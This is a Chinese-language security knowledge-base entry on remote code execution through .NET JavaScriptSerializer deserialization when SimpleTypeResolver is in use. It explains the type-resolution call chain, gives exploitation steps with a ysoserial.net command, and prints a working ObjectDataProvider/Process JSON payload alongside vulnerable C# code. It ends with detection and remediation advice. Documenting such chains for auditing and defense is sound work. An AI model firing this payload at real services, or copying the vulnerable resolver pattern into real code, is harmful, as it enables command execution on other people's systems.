---
id: web-dotnet-deser-javascriptserializer-simpletyperesolver-objectdataprovider-rce
title: JavaScriptSerializer + SimpleTypeResolver：__type 经 Type.GetType/Activator.CreateInstance 实例化 ObjectDataProvider 执行命令
type: scenario
domain: web
path: web/dotnet/deserialization
technique: javascriptserializer-simpletyperesolver-objectdataprovider-rce
tags:
- dotnet
- deserialization
- javascriptserializer
- simpletyperesolver
- objectdataprovider
- typenamehandling
- ysoserial
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V902
  verified_at: '2026-11-17T11:58:27+08:00'
  notes: 已对照原文全文与11张图片核对：两种构造函数、三个 Deserialize 重载统一封装、BasicDeserialize→DeserializeInternal→字典 __type 判断→ConvertObjectToType/Internal/ConvertDictionaryToObject→SimpleTypeResolver.ResolveType(Type.GetType)→Activator.CreateInstance 调用链与图02-11逐张一致；ysoserial.net -f JavaScriptSerializer 的 ObjectDataProvider/Process/ProcessStartInfo payload 与原文一致。与既有 Json.NET TypeNameHandling 卡（$type 机制不同）、AjaxPro CVE-2021-23758 卡（产品入口，本卡为其底层通用机制）、fastjson 卡均非同一条链，新增成立。原文未给组件版本区间，未设 affected_versions。未验证点：PoC 未本机复现，需 .NET Framework 与 PresentationFramework 环境。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-javascriptserializer-simpletyperesolver-objectdataprovider-rce/
draft: false
kb_aliases:
- JavaScriptSerializer 反序列化
- SimpleTypeResolver RCE
- JavaScriptTypeResolver __type
- System.Web.Script.Serialization
- ysoserial -f JavaScriptSerializer
- ObjectDataProvider JavaScriptSerializer
---

## 一句话结论

ASP.NET 的 `JavaScriptSerializer` 默认使用不带类型解析的构造函数时是安全的；一旦使用 `new JavaScriptSerializer(new SimpleTypeResolver())`（或自定义 `JavaScriptTypeResolver`），反序列化 JSON 中攻击者可控的 `__type` 会经 `SimpleTypeResolver.ResolveType → Type.GetType` 解析并最终 `Activator.CreateInstance` 实例化任意类型；用 ysoserial.net 的 ObjectDataProvider 载荷（Process + ProcessStartInfo）即可在目标进程执行命令。

## 原理

- **两种构造函数**：`public JavaScriptSerializer()` 与 `public JavaScriptSerializer(JavaScriptTypeResolver resolver)`。前者序列化不带类型信息；后者在 JSON 中写入 `__type`（程序集限定类型名），反序列化时按 `__type` 解析类型。
- **反序列化调用链**：`Deserialize<T>(string)` / `Deserialize(string, Type)` / `DeserializeObject(string)` 都封装到 `internal static object Deserialize(JavaScriptSerializer serializer, string input, Type type, int depthLimit)` → `JavaScriptObjectDeserializer.BasicDeserialize` → `DeserializeInternal`。当节点是 Object 类型时先 `DeserializeDictionary` 得到键值字典，若含 `__type` 字段则进入 `ObjectConverter.ConvertObjectToType` → `ConvertObjectToTypeInternal` → `ConvertDictionaryToObject`。
- **可控点**：`ConvertDictionaryToObject` 中 `if (serializer.TypeResolver != null)` 时取 `__type` 值字符串并调用 `serializer.TypeResolver.ResolveType(text)`；`SimpleTypeResolver.ResolveType(id)` 的实现就是 `return Type.GetType(id);`，即 `__type` 完全控制目标类型。
- **实例化**：解析出的 `type2` 最终用于 `Activator.CreateInstance(type2)`（或匹配 `JavaScriptConverter`/可客户端实例化类型时创建），攻击者选择的类型会被无参实例化并按字典赋值属性。
- **gadget**：`System.Windows.Data.ObjectDataProvider`（PresentationFramework）可配置 `ObjectInstance`/`MethodName`，反序列化时对实例调用方法；把 `ObjectInstance` 设为 `System.Diagnostics.Process` 并给其 `StartInfo` 设置 `FileName=cmd, Arguments=/c calc`，再 `MethodName=Start`，赋值过程即触发进程创建。
- **与 Json.NET 的区别**：Json.NET 用 `TypeNameHandling` + `$type`；JavaScriptSerializer 用 `JavaScriptTypeResolver` + `__type`，两者都属于 .NET JSON 反序列化类型注入，gadget 可复用（ObjectDataProvider/TypeConfuseDelegate 等）。

## 触发条件

- 应用反序列化攻击者可控 JSON，且 `JavaScriptSerializer` 构造函数传入了 `SimpleTypeResolver` 或自定义 `JavaScriptTypeResolver`（或自定义 resolver 未做类型白名单）。
- 目标为 .NET Framework（`System.Web.Extensions`），GAC 含 `PresentationFramework`/`System`（ObjectDataProvider/Process 可用）。
- 反序列化结果类型为 `object`/`Object` 或字段类型允许类型替换（`Deserialize<T>` 指定目标类型时，`__type` 仍可在字典转换阶段生效）。
- 未启用严格的自定义类型解析白名单。

## 利用步骤

1. 定位入口：请求体/参数进入 `new JavaScriptSerializer(new SimpleTypeResolver()).DeserializeObject(input)`、`Deserialize<Object>(input)` 或 `Deserialize(input, typeof(object))`；审计是否使用带 resolver 的构造函数。
2. 用 ysoserial.net 生成 payload：`ysoserial.exe -f JavaScriptSerializer -g objectdataprovider -c "cmd /c whoami"`。
3. 发送 JSON（根对象带 `__type` 为 ObjectDataProvider，`MethodName=Start`，`ObjectInstance` 为 Process 且 `StartInfo.FileName/Arguments` 指定命令）。
4. 目标反序列化时 `Type.GetType` → `Activator.CreateInstance` → ODP 调用 `Process.Start`，命令执行。
5. 验证回显/DNSlog；若 ObjectDataProvider 被拦截，可换其他 .NET gadget（TypeConfuseDelegate、ActivitySurrogateSelector 等）。
6. 审计/修复：移除 SimpleTypeResolver，或改用带严格白名单的自定义 resolver；不要反序列化不可信 JSON。

## PoC

ysoserial.net 生成的 JavaScriptSerializer payload（原文）：

```json
{
    "__type": "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
    "MethodName": "Start",
    "ObjectInstance": {
        "__type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
        "StartInfo": {
            "__type": "System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
            "FileName": "cmd",
            "Arguments": "/c calc"
        }
    }
}
```

易受攻击的调用方式（审计特征）：

```csharp
// 带类型解析的反序列化，__type 可控
var serializer = new JavaScriptSerializer(new SimpleTypeResolver());
serializer.Deserialize<Object>(File.ReadAllText("1.json"));
```

原文在本地 demo 中 `Deserialize<Object>` 该 JSON 后弹出计算器。

## 变体与关联

- 关联 [[web-dotnet-deser-ajaxpro-cve-2021-23758-objectdataprovider]]：AjaxPro 内部用带类型解析的 JavaScriptSerializer 反序列化 `object` 参数，是同一机制在产品上的实例（CVE-2021-23758）。
- 关联 [[web-dotnet-deser-telerik-cve-2019-18935-assemblyinstaller]]：Telerik 外部 Type 驱动 JavaScriptSerializer 加载混合模式 DLL 的另一个产品实例。
- 关联 [[web-dotnet-deser-json-net-typenamehandling-objectdataprovider-rce]]：Json.NET 的 `TypeNameHandling`/`$type` 等价类型注入链，gadget 与审计思路相通。
- 变体：自定义 `JavaScriptTypeResolver` 若只做前缀/黑白名单校验，可找白名单类型上的危险方法或换 gadget；`Deserialize<T>` 泛型入口同样可触发。
- 变体：`JavaScriptSerializer` 也用于 ViewState/ASP.NET AJAX 场景，审计时关注所有使用 `SimpleTypeResolver` 的代码。
- 边界：默认构造函数（无 resolver）不解析 `__type`，该链不成立；.NET Core 无 `System.Web.Extensions` 内置 Web 反序列化场景需另找宿主。

## 检测与防御

- 检测：请求体出现 `__type` 字段且指向 `System.Windows.Data.ObjectDataProvider`、`System.Diagnostics.Process`、`PresentationFramework` 等；反序列化异常堆栈出现 `JavaScriptSerializer`/`SimpleTypeResolver`；进程异常创建 cmd/powershell。
- 防御：不要使用 `SimpleTypeResolver`；确需类型信息时用自定义 resolver 做严格白名单（只允许业务 DTO 的具体类型与程序集）；对不可信 JSON 不做带类型解析的反序列化；升级相关产品补丁。
- 代码审计：全局搜索 `SimpleTypeResolver`、`JavaScriptSerializer(`、`DeserializeObject`，逐处核对输入来源与 resolver 校验逻辑。
- 网关/WAF 的 `__type`/`$type` 关键词检测仅作辅助，核心在代码层关闭类型解析。
